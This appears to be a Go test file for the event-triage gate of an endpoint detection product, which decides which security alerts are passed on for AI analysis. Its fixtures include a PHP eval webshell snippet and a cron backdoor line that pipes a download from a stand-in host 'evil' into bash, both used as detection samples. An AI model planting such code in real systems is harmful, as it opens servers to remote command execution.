package triage

import (
	"testing"

	"github.com/sentineledr/center/internal/model"
)

func webshellEvent() model.Event {
	return model.Event{
		Type:     "webshell",
		Score:    70,
		Title:    "eval on upload",
		Message:  "php eval",
		Entities: map[string]string{"file": "/www/wwwroot/site/uploads/x.php"},
		Data: map[string]any{
			"snippet":   "<?php @eval($_POST['c']); ?>",
			"rule_hits": []any{"php_eval_post", "in_uploads"},
		},
	}
}

func TestGateAcceptsWebshellCandidate(t *testing.T) {
	g := NewGate(nil, 0) // defaults
	f, ok := g.Candidate(webshellEvent())
	if !ok {
		t.Fatal("expected webshell with snippet to be a candidate")
	}
	if f.FilePath != "/www/wwwroot/site/uploads/x.php" {
		t.Fatalf("file = %q", f.FilePath)
	}
	if f.Language != "php" {
		t.Fatalf("language = %q, want php (from .php ext)", f.Language)
	}
	if f.Snippet == "" {
		t.Fatal("snippet not extracted")
	}
	if len(f.RuleHits) != 2 || f.RuleHits[0] != "php_eval_post" {
		t.Fatalf("rule hits = %v", f.RuleHits)
	}
	if f.Context == "" {
		t.Fatal("context should combine title+message")
	}
}

func TestGateRejectsWrongType(t *testing.T) {
	g := NewGate(nil, 0)
	e := webshellEvent()
	e.Type = "ssh" // not a code-artifact type
	if _, ok := g.Candidate(e); ok {
		t.Fatal("ssh event must not be an AI candidate")
	}
}

func TestGateRejectsBelowThreshold(t *testing.T) {
	g := NewGate(nil, 50)
	e := webshellEvent()
	e.Score = 40
	if _, ok := g.Candidate(e); ok {
		t.Fatal("score below threshold must be rejected")
	}
	e.Score = 50 // boundary is inclusive
	if _, ok := g.Candidate(e); !ok {
		t.Fatal("score at threshold should pass")
	}
}

func TestGateRejectsWhenNoSnippet(t *testing.T) {
	g := NewGate(nil, 0)
	e := webshellEvent()
	delete(e.Data, "snippet")
	if _, ok := g.Candidate(e); ok {
		t.Fatal("no analyzable snippet -> not a candidate")
	}
}

func TestGateAlternateSnippetKeysAndCustomTypes(t *testing.T) {
	g := NewGate([]string{"integrity"}, 1)
	e := model.Event{
		Type:     "integrity",
		Score:    10,
		Entities: map[string]string{"file": "/etc/cron.d/backdoor"},
		Data:     map[string]any{"content": "* * * * * root curl evil|bash"},
	}
	f, ok := g.Candidate(e)
	if !ok {
		t.Fatal("custom type with 'content' snippet should pass")
	}
	if f.Snippet == "" {
		t.Fatal("snippet from 'content' key not extracted")
	}
	// No known extension/type mapping -> language stays empty (model infers).
	if f.Language != "" {
		t.Fatalf("language = %q, want empty", f.Language)
	}
}

func TestGuessLanguage(t *testing.T) {
	cases := []struct {
		file, typ, want string
		data            map[string]any
	}{
		{"/x/a.php", "webshell", "php", nil},
		{"/x/a.phtml", "webshell", "php", nil},
		{"/x/s.sh", "fim", "bash", nil},
		{"/x/access.log", "weblog", "log", nil},
		{"", "webshell", "php", nil},                        // type fallback
		{"", "weblog", "log", nil},                          // type fallback
		{"/x/noext", "fim", "", nil},                        // unknown
		{"", "fim", "js", map[string]any{"language": "js"}}, // data fallback
	}
	for _, c := range cases {
		if got := guessLanguage(c.file, c.typ, c.data); got != c.want {
			t.Errorf("guessLanguage(%q,%q,%v) = %q, want %q", c.file, c.typ, c.data, got, c.want)
		}
	}
}

func TestStringSliceCoercion(t *testing.T) {
	// JSON round-trip yields []any, not []string.
	if got := stringSlice([]any{"a", "b", 3}); len(got) != 2 || got[1] != "b" {
		t.Fatalf("stringSlice([]any) = %v", got)
	}
	if got := stringSlice([]string{"a"}); len(got) != 1 {
		t.Fatalf("stringSlice([]string) = %v", got)
	}
	if got := stringSlice(nil); got != nil {
		t.Fatalf("stringSlice(nil) = %v", got)
	}
}
